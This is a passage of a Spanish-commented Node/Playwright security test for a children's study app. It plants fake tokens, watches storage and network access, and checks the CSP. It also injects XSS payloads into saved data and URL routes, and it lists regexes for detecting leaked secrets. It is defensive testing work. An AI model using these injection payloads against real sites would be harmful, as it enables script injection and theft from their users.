#!/usr/bin/env node
/*
 * Prueba de seguridad (y de uso normal) de Repaso Cole.
 *
 *   cd pruebas && npm ci --ignore-scripts && node seguridad.mjs
 *
 * GitHub la ejecuta sola en cada cambio (.github/workflows/seguridad.yml) y se puede lanzar a mano
 * desde la pestaña Actions → «Pruebas de seguridad» → «Run workflow».
 *
 * Qué hace:
 *  1. Revisión estática: CSP, nada cargado de otras webs, ningún secreto en los archivos ni en el
 *     historial de git, SVG sin código, HTML solo por un punto controlado.
 *  2. En un Chrome real, deja en el almacenamiento del sitio un token de Habitica FALSO (clave de la
 *     app Hábitos) y una contraseña de Vacaciones FALSA, vigila cada acceso al almacenamiento y a la
 *     red, usa la app de punta a punta y comprueba que nunca los lee ni los envía.
 *  3. Ataques: datos guardados manipulados, rutas con código, índice y temas manipulados, abrir la
 *     app dentro de otra web, y que la CSP bloquea el código inyectado.
 *
 * Variables opcionales: RAIZ (carpeta de la web; por defecto la del repo), CHROME_PATH.
 * Sale con código 1 si algo falla.
 */
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright-core';

const AQUI = path.dirname(fileURLToPath(import.meta.url));
const RAIZ = path.resolve(process.env.RAIZ || path.join(AQUI, '..'));
const BASE = '/repaso-cole/';

// Valores FALSOS que se dejan en el navegador como si fueran de las otras apps del dominio.
const TOKEN_FALSO = 'FALSO-TOKEN-HABITICA-no-es-real-7d1c';
const USUARIO_FALSO = 'FALSO-USUARIO-HABITICA-0000';
const CLAVE_FALSA = 'FALSA-CONTRASENA-VACACIONES-no-es-real-93kq';
const SECRETOS = [TOKEN_FALSO, USUARIO_FALSO, CLAVE_FALSA];

let fallos = 0;
function ok(cond, texto, detalle) {
  if (cond) console.log('  ✅ ' + texto);
  else { fallos++; console.log('  ❌ ' + texto + (detalle ? '\n       → ' + String(detalle).slice(0, 600) : '')); }
  return cond;
}
function titulo(t) { console.log('\n▶ ' + t); }

/* ============================ 1. Revisión estática ============================ */

function leer(rel) { return fs.readFileSync(path.join(RAIZ, rel), 'utf8'); }
function archivos(dir, filtro, lista = []) {
  if (!fs.existsSync(dir)) return lista;
  for (const f of fs.readdirSync(dir)) {
    if (f === '.git' || f === 'node_modules') continue;
    const r = path.join(dir, f);
    if (fs.statSync(r).isDirectory()) archivos(r, filtro, lista);
    else if (filtro(f)) lista.push(r);
  }
  return lista;
}

// Patrones de secretos reales (tokens de GitHub, claves de nube, claves privadas, asignaciones de tokens…).
const PATRONES_SECRETO = [
  /gh[pousr]_[A-Za-z0-9]{30,}/,
  /github_pat_[A-Za-z0-9_]{30,}/,
  /AKIA[0-9A-Z]{16}/,
  /AIza[0-9A-Za-z_-]{35}/,
  /xox[baprs]-[0-9A-Za-z-]{10,}/,
  /sk-[A-Za-z0-9_-]{20,}/,
  /-----BEGIN [A-Z ]*PRIVATE KEY-----/,
  /\b[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\b/i, // formato de token/usuario de Habitica
  /(api[_-]?key|api[_-]?token|apitoken|access[_-]?token|secret|password|passwd|contrase(ñ|n)a|x-api-key|x-api-user)\s*["']?\s*[:=]\s*["'][^"'\s]{8,}["']/i
];

function buscarSecretos(texto) {
  const hallados = [];
  texto.split('\n').forEach((l, n) => {
    for (const p of PATRONES_SECRETO) if (p.test(l)) { hallados.push((n + 1) + ': ' + l.trim().slice(0, 120)); break; }
  });
  return hallados;
}

function revisionEstatica() {
  titulo('Revisión estática del código');
  const html = leer('index.html');

  // CSP
  const m = /<meta\s+http-equiv="Content-Security-Policy"\s+content="([^"]+)"/i.exec(html);
  if (ok(!!m, 'index.html tiene una política de seguridad (CSP) en <meta>')) {
    const dir = {};
    m[1].split(';').map(s => s.trim()).filter(Boolean).forEach(s => { const [k, ...v] = s.split(/\s+/); dir[k] = v; });
    ok(String(dir['default-src']) === "'none'", "CSP: default-src 'none' (todo prohibido salvo lo que se permite)", dir['default-src']);
    ok(String(dir['script-src']) === "'self'", "CSP: script-src solo 'self' (sin scripts en línea, sin eval, sin otras webs)", dir['script-src']);
    ok(String(dir['object-src']) === "'none'" && String(dir['base-uri']) === "'none'", "CSP: object-src y base-uri 'none'");
    ok(!/unsafe-inline|unsafe-eval|unsafe-hashes|wasm-unsafe|data:|blob:|\*|https?:/.test(m[1]),
      'CSP: sin unsafe-inline, unsafe-eval, data:, blob:, comodines ni dominios externos', m[1]);
    ['style-src', 'img-src', 'font-src', 'connect-src'].forEach(d => ok(String(dir[d]) === "'self'", 'CSP: ' + d + " solo 'self'", dir[d]));
  }
  const cspPos = html.search(/http-equiv="Content-Security-Policy"/i);
  const primerRecurso = html.search(/<(script|link)\b/i);
  ok(cspPos >= 0 && cspPos < primerRecurso, 'La CSP va antes de cualquier script o estilo');
  ok(/<script src="js\/seguridad\.js[^"]*"><\/script>/.test(html.slice(0, html.indexOf('</head>'))), 'Protección contra marcos (js/seguridad.js) cargada en el <head>');
  ok(!/<script(?![^>]*\bsrc=)[^>]*>/i.test(html), 'index.html no tiene scripts en línea');
  ok(!/\son[a-z]+\s*=/i.test(html), 'index.html no tiene atributos on…= (código en línea)');

  // Nada cargado de otras webs
  const propios = ['index.html', 'manifest.webmanifest']
    .concat(archivos(path.join(RAIZ, 'css'), f => f.endsWith('.css')).map(f => path.relative(RAIZ, f)))
    .concat(archivos(path.join(RAIZ, 'js'), f => f.endsWith('.js')).map(f => path.relative(RAIZ, f)));
  const externos = [];
  propios.forEach(rel => {
    const t = leer(rel);
    (t.match(/(https?:)?\/\/[a-z0-9.-]+\.[a-z]{2,}[^\s"')]*/gi) || []).forEach(u => externos.push(rel + ': ' + u));
    if (/@import/i.test(t)) externos.push(rel + ': @import');
  });
  ok(!externos.length, 'Ningún archivo de la web carga nada de otras webs (CDN, Google Fonts…)', externos.join(' | '));
  ok(fs.existsSync(path.join(RAIZ, 'css/fuentes.css')) && archivos(path.join(RAIZ, 'fuentes'), f => f.endsWith('.woff2')).length >= 7,
    'Las tipografías están copiadas en el repositorio (fuentes/*.woff2)');

  // HTML solo por un punto controlado; nada de eval
  const js = archivos(path.join(RAIZ, 'js'), f => f.endsWith('.js')).map(f => [path.relative(RAIZ, f), fs.readFileSync(f, 'utf8')]);
  const asignaciones = js.flatMap(([r, t]) => (t.match(/\.innerHTML\s*=(?!=)/g) || []).map(() => r));
  ok(asignaciones.length === 1 && asignaciones[0] === 'js/app.js', 'innerHTML solo se usa en un sitio (ponerHtml de js/app.js)', asignaciones.join(', '));
  const peligrosos = js.filter(([, t]) => /insertAdjacentHTML|outerHTML\s*=|document\.write|\beval\s*\(|new Function|set(Timeout|Interval)\(\s*['"`]/.test(t)).map(([r]) => r);
  ok(!peligrosos.length, 'Sin insertAdjacentHTML, outerHTML, document.write, eval ni new Function', peligrosos.join(', '));
  const conStyle = js.filter(([, t]) => /\sstyle="/.test(t)).map(([r]) => r);
  ok(!conStyle.length, 'Ningún style="" en el HTML generado (la CSP lo bloquearía)', conStyle.join(', '));

  // SVG sin código (un SVG con script abierto directamente leería el almacenamiento de todas las apps)
  const svgMal = archivos(RAIZ, f => /\.svg$/i.test(f)).filter(f => {
    const t = fs.readFileSync(f, 'utf8');
    return /<script|\son[a-z]+\s*=|javascript:|<foreignObject|<iframe|<embed|<object|(xlink:)?href\s*=\s*["'](?!#)/i.test(t);
  }).map(f => path.relative(RAIZ, f));
  ok(!svgMal.length, 'Las imágenes SVG no contienen código ni enlaces externos', svgMal.join(', '));
  const htmlExtra = archivos(RAIZ, f => /\.(html?|xhtml|svgz)$/i.test(f)).map(f => path.relative(RAIZ, f)).filter(r => r !== 'index.html');
  ok(!htmlExtra.length, 'No hay más páginas HTML publicadas que index.html', htmlExtra.join(', '));

  // Secretos en los archivos
  const textos = archivos(RAIZ, f => /\.(js|mjs|json|md|html|css|txt|yml|yaml|webmanifest|svg|env|cfg|ini)$/i.test(f) || f.startsWith('.env'))
    .filter(f => !path.relative(RAIZ, f).startsWith('pruebas' + path.sep) && !/package-lock\.json$/.test(f));
  const enArchivos = textos.flatMap(f => buscarSecretos(fs.readFileSync(f, 'utf8')).map(h => path.relative(RAIZ, f) + ':' + h));
  ok(!enArchivos.length, 'Ningún token, clave o contraseña en los archivos del repositorio', enArchivos.join(' | '));

  // Secretos en el historial de git (todas las versiones de todos los archivos)
  let historial = null;
  try {
    historial = execFileSync('git', ['-C', RAIZ, 'log', '-p', '--all', '--no-color', '--format=commit %H', '--', '.', ':(exclude)pruebas', ':(exclude)*.woff2'],
      { encoding: 'utf8', maxBuffer: 512 * 1024 * 1024, stdio: ['ignore', 'pipe', 'ignore'] });
  } catch (e) { historial = null; }
  if (historial === null) console.log('  ⚪ Historial de git no disponible aquí (se revisa en GitHub Actions)');
  else {
    const enHist = buscarSecretos(historial.split('\n').filter(l => /^[+-]/.test(l) && !/^(\+\+\+|---)/.test(l)).join('\n'));
    ok(!enHist.length, 'Ningún secreto en el historial de git', enHist.slice(0, 5).join(' | '));
  }
}

/* ============================ 2. Servidor local ============================ */

const TIPOS = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.css': 'text/css; charset=utf-8',
  '.json': 'application/json; charset=utf-8', '.md': 'text/markdown; charset=utf-8', '.svg': 'image/svg+xml', '.png': 'image/png',
  '.woff2': 'font/woff2', '.webmanifest': 'application/manifest+json', '.txt': 'text/plain; charset=utf-8' };

function servidorApp() {
  return http.createServer((req, res) => {
    const url = new URL(req.url, 'http://x');
    let rel = decodeURIComponent(url.pathname);
    if (!rel.startsWith(BASE)) { res.writeHead(404); return res.end(); }
    rel = rel.slice(BASE.length) || 'index.html';
    if (rel.endsWith('/')) rel += 'index.html';
    const ruta = path.resolve(RAIZ, rel);
    if (!ruta.startsWith(RAIZ + path.sep) || ruta.includes(`${path.sep}.git`) || !fs.existsSync(ruta) || fs.statSync(ruta).isDirectory()) {
      res.writeHead(404); return res.end('no');
    }
    res.writeHead(200, { 'Content-Type': TIPOS[path.extname(ruta)] || 'application/octet-stream', 'Cache-Control': 'no-store' });
    fs.createReadStream(ruta).pipe(res);
  });
}

function servidorOtraWeb(urlApp) {
  // Una web ajena que intenta mostrar la app dentro de un iframe.
  return http.createServer((req, res) => {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end('<!doctype html><title>Otra web</title><h1>Web ajena</h1><iframe id="marco" src="' + urlApp + '" width="400" height="600"></iframe>');
  });
}

function escuchar(srv) { return new Promise(r => srv.listen(0, '127.0.0.1', () => r(srv.address().port))); }

/* ============================ 3. Espía del navegador ============================ */

// Se ejecuta en cada página ANTES que el código de la app: deja los secretos falsos y vigila los accesos.
function espia({ token, usuario, clave }) {
  const PROPIA = /^repasoCole\./;
  const log = (tipo, detalle) => { try { (window.__accesos = window.__accesos || []).push(tipo + ': ' + String(detalle)); } catch (e) {} };
  window.__accesos = [];
  window.__violaciones = [];
  document.addEventListener('securitypolicyviolation', e => window.__violaciones.push(e.violatedDirective + ' ← ' + (e.blockedURI || e.sourceFile || '')));

  const proto = Storage.prototype;
  const real = { getItem: proto.getItem, setItem: proto.setItem, removeItem: proto.removeItem, clear: proto.clear, key: proto.key };
  // Dejar los secretos falsos de las otras apps del dominio (antes de vigilar).
  try {
    real.setItem.call(localStorage, 'habitos_v1_hab', JSON.stringify({ userId: usuario, apiToken: token }));
    real.setItem.call(localStorage, 'vacaciones_v1_clave', clave);
    real.setItem.call(localStorage, 'vacaciones.contrasena', clave);
    real.setItem.call(sessionStorage, 'vacaciones_sesion', clave);
  } catch (e) {}
  try {
    const peticion = indexedDB.open('vacaciones', 1);
    peticion.onupgradeneeded = () => peticion.result.createObjectStore('secretos');
    peticion.onsuccess = () => { try { const tx = peticion.result.transaction('secretos', 'readwrite'); tx.objectStore('secretos').put(clave, 'contrasena'); tx.oncomplete = () => peticion.result.close(); } catch (e) {} };
  } catch (e) {}

  // Vigilar el almacenamiento: solo se permiten claves «repasoCole.*».
  proto.getItem = function (k) { if (!PROPIA.test(String(k))) log('localStorage.getItem', k); return real.getItem.call(this, k); };
  proto.setItem = function (k, v) { if (!PROPIA.test(String(k))) log('localStorage.setItem', k); return real.setItem.call(this, k, v); };
  proto.removeItem = function (k) { if (!PROPIA.test(String(k))) log('localStorage.removeItem', k); return real.removeItem.call(this, k); };
  proto.clear = function () { log('localStorage.clear', '(borra los datos de todas las apps)'); return real.clear.call(this); };
  proto.key = function (i) { log('localStorage.key', i); return real.key.call(this, i); };
  const longitud = Object.getOwnPropertyDescriptor(proto, 'length');
  Object.defineProperty(proto, 'length', { configurable: true, get() { log('localStorage.length', '(cuenta las claves de todas las apps)'); return longitud.get.call(this); } });
  ['localStorage', 'sessionStorage'].forEach(nombre => {
    let st;
    try { st = window[nombre]; } catch (e) { return; }
    const ajena = p => typeof p === 'string' && !(p in proto) && !PROPIA.test(p);
    const proxy = new Proxy(st, {
      get(t, p) { if (ajena(p)) log(nombre + '[clave]', p); const v = Reflect.get(t, p); return typeof v === 'function' ? v.bind(t) : v; },
      set(t, p, v) { if (ajena(p)) log(nombre + '[clave]=', p); real.setItem.call(t, p, v); return true; },
      has(t, p) { if (ajena(p)) log(nombre + ' in', p); return Reflect.has(t, p); },
      ownKeys(t) { log(nombre + ' enumerar', '(lista las claves de todas las apps)'); return Reflect.ownKeys(t); },
      getOwnPropertyDescriptor(t, p) { if (ajena(p)) log(nombre + ' descriptor', p); return Reflect.getOwnPropertyDescriptor(t, p); },
      deleteProperty(t, p) { if (ajena(p)) log(nombre + ' delete', p); return Reflect.deleteProperty(t, p); }
    });
    try { Object.defineProperty(window, nombre, { configurable: true, get: () => proxy }); } catch (e) { log('espía', 'no se pudo vigilar ' + nombre); }
  });

  // IndexedDB, caché y cookies (también compartidos por todo el dominio).
  if (window.IDBFactory) {
    const open = IDBFactory.prototype.open, del = IDBFactory.prototype.deleteDatabase, dbs = IDBFactory.prototype.databases;
    IDBFactory.prototype.open = function (n, v) { if (!PROPIA.test(String(n))) log('indexedDB.open', n); return open.apply(this, arguments); };
    IDBFactory.prototype.deleteDatabase = function (n) { if (!PROPIA.test(String(n))) log('indexedDB.deleteDatabase', n); return del.apply(this, arguments); };
    if (dbs) IDBFactory.prototype.databases = function () { log('indexedDB.databases', '(lista las bases de datos de todas las apps)'); return dbs.apply(this, arguments); };
  }
  if (window.CacheStorage) {
    const CS = CacheStorage.prototype;
    ['open', 'has', 'delete'].forEach(f => { const o = CS[f]; CS[f] = function (n) { if (!PROPIA.test(String(n))) log('caches.' + f, n); return o.apply(this, arguments); }; });
    ['keys', 'match'].forEach(f => { const o = CS[f]; CS[f] = function () { log('caches.' + f, '(mira las cachés de todas las apps)'); return o.apply(this, arguments); }; });
  }
  const cookie = Object.getOwnPropertyDescriptor(Document.prototype, 'cookie');
  if (cookie) Object.defineProperty(Document.prototype, 'cookie', { configurable: true, get() { log('document.cookie', 'lectura'); return cookie.get.call(this); }, set(v) { log('document.cookie', 'escritura'); cookie.set.call(this, v); } });
  if (navigator.serviceWorker) {
    const reg = navigator.serviceWorker.register.bind(navigator.serviceWorker);
    navigator.serviceWorker.register = function (url, opc) {
      const u = new URL(url, location.href), alcance = new URL((opc && opc.scope) || './', u);
      if (!u.pathname.startsWith('/repaso-cole/') || !alcance.pathname.startsWith('/repaso-cole/')) log('serviceWorker.register', u.pathname + ' alcance ' + alcance.pathname);
      return reg(url, opc);
    };
  }
}

/* ============================ 4. Pruebas en el navegador ============================ */

function buscarChrome() {
  const candidatos = [process.env.CHROME_PATH, '/usr/bin/google-chrome', '/usr/bin/google-chrome-stable', '/opt/google/chrome/chrome',
    '/usr/bin/chromium', '/usr/bin/chromium-browser', '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
    'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe'].filter(Boolean);
  return candidatos.find(c => fs.existsSync(c));
}

async function main() {
  console.log('Prueba de seguridad de Repaso Cole · carpeta: ' + RAIZ);
  revisionEstatica();

  const srvApp = servidorApp(); const puerto = await escuchar(srvApp);
  const ORIGEN = 'http://127.0.0.1:' + puerto;
  const URL_APP = ORIGEN + BASE;
  const srvOtra = servidorOtraWeb(URL_APP); const puertoOtra = await escuchar(srvOtra);
  const URL_OTRA = 'http://127.0.0.1:' + puertoOtra + '/';

  const exe = buscarChrome();
  if (!exe) { console.log('\n❌ No se encuentra Chrome. Indica la ruta con CHROME_PATH.'); process.exit(1); }
  const navegador = await chromium.launch({ executablePath: exe, headless: true, args: ['--no-sandbox'] });

  // Crea un contexto vigilado. «sinCSP» desactiva la CSP para comprobar que el código por sí solo no inyecta nada.
  async function contexto({ sinCSP = false, guardado = null, plegado = null } = {}) {
    const ctx = await navegador.newContext({ bypassCSP: sinCSP, serviceWorkers: 'block' });
    ctx.setDefaultTimeout(8000);
    // Primero (si hace falta) se siembra un progreso guardado; después se instala el espía.
    if (guardado || plegado) {
      await ctx.addInitScript(([g, p]) => {
        try {
          if (sessionStorage.getItem('__sembrado')) return; // solo la primera carga
          localStorage.setItem('repasoCole.v1', g);
          if (p) localStorage.setItem('repasoCole.plegado', p);
          sessionStorage.setItem('__sembrado', '1');
        } catch (e) { /* documentos sin almacenamiento (p. ej. el icono SVG) */ }
      }, [guardado ? JSON.stringify(guardado) : null, plegado ? JSON.stringify(plegado) : null]);
    }
    await ctx.addInitScript(espia, { token: TOKEN_FALSO, usuario: USUARIO_FALSO, clave: CLAVE_FALSA });
    const peticiones = [], errores = [];
    ctx.on('request', r => peticiones.push({ url: r.url(), cuerpo: r.postData() || '', req: r }));
    ctx.on('requestfailed', r => { const p = peticiones.find(x => x.req === r); if (p) p.fallo = r.failure() && r.failure().errorText; });
    // Nada sale a Internet durante la prueba (y queda apuntado en «peticiones» si se intenta).
    await ctx.route(u => !u.href.startsWith(ORIGEN) && !u.href.startsWith(URL_OTRA), r => r.abort());
    ctx.on('page', p => p.on('pageerror', e => errores.push(e.message)));
    return { ctx, peticiones, errores };
  }

  // Ejecuta un escenario; si algo se rompe (la app no carga, falta un botón…), cuenta como fallo y sigue con el resto.
  async function escenario(fn) {
    try { await fn(); }
    catch (e) { ok(false, 'El escenario no ha podido completarse (la app no responde como debería)', e.message.split('\n')[0]); }
    finally { for (const c of navegador.contexts()) await c.close().catch(() => {}); }
  }

  async function estado(page) {
    return page.evaluate(() => ({ accesos: window.__accesos || [], violaciones: window.__violaciones || [], xss: window.__xss, html: document.documentElement.outerHTML }));
  }

  // Comprobaciones comunes al final de cada escenario.
  async function comprobarAislamiento(nombre, page, peticiones) {
    const e = await estado(page);
    ok(!e.accesos.length, nombre + ': no toca el almacenamiento de otras apps (token de Habitica, contraseña de Vacaciones…)', e.accesos.join(' | '));
    const fuera = peticiones.filter(p => !p.url.startsWith(ORIGEN) && !p.url.startsWith(URL_OTRA)).map(p => p.url);
    ok(!fuera.length, nombre + ': no se conecta a ningún otro dominio', fuera.join(' | '));
    const fuga = peticiones.filter(p => SECRETOS.some(s => p.url.includes(s) || p.cuerpo.includes(s))).map(p => p.url);
    ok(!fuga.length, nombre + ': no envía los secretos falsos en ninguna petición', fuga.join(' | '));
    ok(!SECRETOS.some(s => e.html.includes(s)), nombre + ': los secretos falsos no aparecen en la página');
    return e;
  }

  async function responderExamen(page) {
    for (let n = 0; n < 60; n++) {
      if (await page.$('.resultado__nota, .resultado__mensaje')) return true;
      if (await page.$('[data-accion="responder"]')) await page.click('[data-accion="responder"]');
      else if (await page.$('form.escribir input:not([disabled])')) { await page.fill('form.escribir input', 'x'); await page.press('form.escribir input', 'Enter'); }
      else if (await page.$('[data-accion="marcar"]')) { await page.click('[data-accion="marcar"]'); await page.click('[data-accion="comprobar"]'); }
      else if (await page.$('[data-accion="pieza"]')) { while (await page.$('[data-accion="pieza"]')) await page.click('[data-accion="pieza"]'); await page.click('[data-accion="comprobar"]'); }
      else if (await page.$('[data-accion="categoria"]')) {
        const items = await page.$$eval('.clasif__item', l => l.length);
        for (let k = 0; k < items; k++) await page.click('[data-accion="categoria"][data-item="' + k + '"][data-cat="0"]');
        await page.click('[data-accion="comprobar"]');
      } else if (await page.$('select[data-par]')) {
        const nsel = await page.$$eval('select[data-par]', l => l.length);
        for (let k = 0; k < nsel; k++) await page.selectOption('select[data-par="' + k + '"]', { index: 1 });
        await page.click('[data-accion="comprobar"]');
      } else if (await page.$('form.huecos')) {
        for (const h of await page.$$('form.huecos input[data-hueco]')) await h.fill('x');
        const sels = await page.$$eval('form.huecos select[data-hueco]', l => l.length);
        for (let k = 0; k < sels; k++) await page.selectOption('form.huecos select[data-hueco]:nth-of-type(' + (k + 1) + ')', { index: 1 }).catch(() => {});
        await page.click('form.huecos button[type="submit"]');
      } else return false;
      await page.click('[data-accion="siguiente"]');
    }
    return false;
  }

  try {
    /* ---------- Uso normal ---------- */
    titulo('Uso normal (con los secretos falsos de Hábitos y Vacaciones en el navegador)');
    await escenario(async () => {
      const { ctx, peticiones, errores } = await contexto();
      const page = await ctx.newPage();
      await page.goto(URL_APP);
      await page.waitForSelector('.perfil');
      ok(await page.$$eval('.perfil', l => l.length) === 2, 'Muestra los dos perfiles');
      await page.click('.perfil[data-id="nino"] .perfil__nombre');
      await page.waitForSelector('.asignatura');
      ok((await page.$$('.asignatura')).length >= 4, 'Pantalla de inicio con las asignaturas');
      await page.evaluate(() => document.fonts.ready);
      const fuentes = await page.evaluate(() => ({ baloo: document.fonts.check('800 20px "Baloo 2"'), nunito: document.fonts.check('400 16px Nunito'),
        cargadas: [...document.fonts].filter(f => f.status === 'loaded').map(f => f.family + ' ' + f.weight) }));
      ok(fuentes.baloo && fuentes.nunito && peticiones.some(p => p.url.startsWith(URL_APP + 'fuentes/')), 'Las tipografías Baloo 2 y Nunito se cargan desde el propio sitio', JSON.stringify(fuentes));
      const colorAsig = await page.$eval('.asignatura', el => getComputedStyle(el).getPropertyValue('--c').trim());
      ok(/^#/.test(colorAsig), 'Los colores de cada asignatura se aplican (estilos compatibles con la CSP)', colorAsig);

      await page.goto(URL_APP + '#/tema/5-nat-05');
      await page.waitForSelector('.apuntes details');
      ok(await page.$$eval('.apuntes details', l => l.length) > 2, 'Los apuntes se muestran con sus apartados plegables');
      for (const img of await page.$$('.apuntes img')) { await img.scrollIntoViewIfNeeded(); await img.evaluate(i => i.decode().catch(() => {})); }
      const imgs = await page.$$eval('.apuntes img', l => l.map(i => ({ src: i.getAttribute('src'), ok: i.complete && i.naturalWidth > 0 })));
      ok(imgs.length > 0 && imgs.every(i => i.ok), 'Los esquemas SVG del tema se ven', JSON.stringify(imgs));
      await page.evaluate(() => window.scrollTo(0, 0));
      await page.click('.apuntes details.apartado > summary');
      ok(!!(await page.evaluate(() => localStorage.getItem('repasoCole.plegado'))), 'Plegar un apartado se recuerda');

      await page.click('.botones [data-accion="empezar-examen"]');
      await page.waitForSelector('.pregunta');
      ok(await responderExamen(page), 'Se puede hacer un examen completo (todos los tipos de pregunta) hasta la nota');
      const guardado = JSON.parse(await page.evaluate(() => localStorage.getItem('repasoCole.v1')));
      ok(guardado && guardado.progreso.nino['5-nat-05'] && guardado.progreso.nino['5-nat-05'].intentos === 1 && guardado.historial.nino.length === 1,
        'El resultado se guarda en el progreso y el historial');
      await page.reload();
      await page.goto(URL_APP + '#/progreso');
      await page.waitForSelector('.historial li');
      ok(true, 'Tras recargar, «Mi progreso» muestra el examen hecho');
      const e = await comprobarAislamiento('Uso normal', page, peticiones);
      ok(!e.violaciones.length, 'Uso normal: la CSP no bloquea nada de la propia app', e.violaciones.join(' | '));
      ok(!errores.length, 'Uso normal: sin errores de JavaScript', errores.join(' | '));
      await ctx.close();
    });

    /* ---------- Progreso ya guardado ---------- */
    titulo('Compatibilidad con el progreso que ya hay guardado');
    await escenario(async () => {
      const previo = {
        activo: 'nina',
        perfiles: [
          { id: 'nino', apodo: 'Campeón', avatar: '🐼', color: '#FFD8A8', curso: 6 },
          { id: 'nina', apodo: 'Estrella', avatar: '🦄', color: '#E9D5FF', curso: 5 }
        ],
        progreso: {
          nino: { '6-mat-01': { leido: true, intentos: 3, ultima: 7.5, mejor: 8.25, fecha: '2026-11-02T17:00:00.000Z', fallos: ['abc123', '1x9z'] } },
          nina: { '5-nat-05': { leido: true, intentos: 1, ultima: 4, mejor: 4, fecha: '2026-11-03T17:00:00.000Z', fallos: [], nodadas: ['q1w2e3'] }, '5-mat-01': { leido: true } }
        },
        historial: { nino: [{ tema: '6-mat-01', nota: 8.25, fecha: '2026-11-02T17:00:00.000Z' }], nina: [{ tema: '5-nat-05', nota: 4, fecha: '2026-11-03T17:00:00.000Z' }] },
        vista: { nina: 6 }
      };
      const { ctx, peticiones, errores } = await contexto({ guardado: previo, plegado: { '5-nat-05': ['0'] } });
      const page = await ctx.newPage();
      await page.goto(URL_APP);
      await page.waitForSelector('.asignatura');
      ok((await page.textContent('.barra__titulo')).includes('Estrella'), 'Mantiene el perfil activo y el apodo');
      await page.click('[data-accion="cambiar-perfil"]');
      await page.waitForSelector('.perfil');
      const tarjetas = await page.$$eval('.perfil', l => l.map(x => x.textContent));
      ok(tarjetas[0].includes('Campeón') && tarjetas[0].includes('🐼') && tarjetas[0].includes('6º'), 'Mantiene apodo, avatar y curso del otro perfil', tarjetas[0]);
      const tras = JSON.parse(await page.evaluate(() => localStorage.getItem('repasoCole.v1')));
      ok(JSON.stringify(tras.progreso) === JSON.stringify(previo.progreso) && JSON.stringify(tras.historial) === JSON.stringify(previo.historial) &&
        JSON.stringify(tras.vista) === JSON.stringify(previo.vista), 'No se pierde nada del progreso, el historial ni la vista guardados', JSON.stringify(tras));
      await comprobarAislamiento('Progreso guardado', page, peticiones);
      ok(!errores.length, 'Progreso guardado: sin errores de JavaScript', errores.join(' | '));
      await ctx.close();
    });

    /* ---------- Ataque: datos guardados manipulados ---------- */
    // Cada carga empieza por <i id=xss> (corto, para que sobreviva a recortes) y sigue con código.
    const CARGA = n => '<i id=xss><img src=x onerror="window.__xss=\'' + n + '\'"><svg onload="window.__xss=\'' + n + '\'">';
    const malicioso = {
      activo: 'nino',
      perfiles: [
        { id: 'nino', apodo: CARGA('apodo'), avatar: CARGA('avatar'), color: 'red" onmouseover="window.__xss=1', curso: '5' + CARGA('curso') },
        { id: '"><img src=x onerror="window.__xss=\'id\'">', apodo: 'x', avatar: '🦁', color: '#fff', curso: 5 },
        { id: '__proto__', apodo: 'p', avatar: '🦁', color: '#fff', curso: 5 }
      ],
      progreso: { nino: { '5-mat-01': { leido: CARGA('leido'), intentos: CARGA('intentos'), mejor: CARGA('mejor'), fecha: CARGA('fecha'), fallos: [CARGA('fallo')], nodadas: CARGA('nodadas') } } },
      historial: { nino: [{ tema: CARGA('tema'), nota: CARGA('nota'), fecha: CARGA('hfecha') }, { tema: '5-mat-01', nota: '<b>9</b>', fecha: 'x' }] },
      vista: { nino: CARGA('vista') }
    };
    for (const sinCSP of [true, false]) {
      titulo('Ataque: datos guardados manipulados por otra app del dominio ' + (sinCSP ? '(sin CSP: prueba el código)' : '(con CSP)'));
      await escenario(async () => {
      const { ctx, peticiones, errores } = await contexto({ sinCSP, guardado: malicioso, plegado: { '5-mat-01': CARGA('plegado') } });
      const page = await ctx.newPage();
      const INYECTADO = () => [...document.querySelectorAll('*')].filter(el => el.id === 'xss' || [...el.attributes].some(a => /^on/i.test(a.name)) || (el.tagName === 'IMG' && el.getAttribute('src') === 'x')).map(el => el.outerHTML.slice(0, 80));
      const inyectado = [];
      await page.goto(URL_APP);
      await page.waitForFunction(() => !document.querySelector('#app > .cargando')).catch(() => {});
      // Se recorre cada pantalla y se mira el HTML en cada una (cada pantalla sustituye a la anterior).
      for (const ruta of ['#/', '#/inicio', '#/progreso', '#/asignatura/5/matematicas', '#/tema/5-mat-01']) {
        await page.goto(URL_APP + ruta); await page.waitForTimeout(300);
        inyectado.push(...(await page.evaluate(INYECTADO)).map(x => ruta + ' ' + x));
        if (ruta === '#/') {
          const ed = await page.$('[data-accion="editar-perfil"]');
          if (ed) { await ed.click(); await page.waitForTimeout(150); inyectado.push(...(await page.evaluate(INYECTADO)).map(x => 'diálogo ' + x)); const no = await page.$('[data-no]'); if (no) await no.click(); }
        }
      }
      await page.waitForTimeout(400);
      const e = await estado(page);
      ok(!e.xss, 'No se ejecuta el código metido en los datos guardados', e.xss);
      ok(!inyectado.length, 'No aparece HTML inyectado en la página', inyectado.join(' | '));
      if (!sinCSP) await comprobarAislamiento('Datos manipulados', page, peticiones);
      ok(!errores.length, 'La app sigue funcionando sin errores con datos basura', errores.join(' | '));
      await ctx.close();
      });
    }

    /* ---------- Ataque: rutas (URL) con código ---------- */
    titulo('Ataque: direcciones con código');
    await escenario(async () => {
      const { ctx, peticiones, errores } = await contexto({ sinCSP: true });
      const page = await ctx.newPage();
      await page.goto(URL_APP);
      await page.click('.perfil[data-id="nino"] .perfil__nombre');
      for (const h of ['#/tema/<img src=x onerror=window.__xss=1>', '#/asignatura/5/<svg onload=window.__xss=2>', '#/examen/"><img src=x onerror=window.__xss=3>',
        '#/asignatura/<img src=x onerror=window.__xss=4>/lengua', '#/tema/__proto__', '#/javascript:window.__xss=5']) {
        await page.goto(URL_APP + h); await page.waitForTimeout(150);
      }
      const e = await estado(page);
      ok(!e.xss, 'Las direcciones manipuladas no ejecutan código', e.xss);
      ok(!errores.length, 'Sin errores de JavaScript con direcciones raras', errores.join(' | '));
      await comprobarAislamiento('Direcciones', page, peticiones);
      await ctx.close();
    });

    /* ---------- Ataque: índice y tema manipulados ---------- */
    titulo('Ataque: índice y apuntes manipulados (sin CSP: prueba el código)');
    await escenario(async () => {
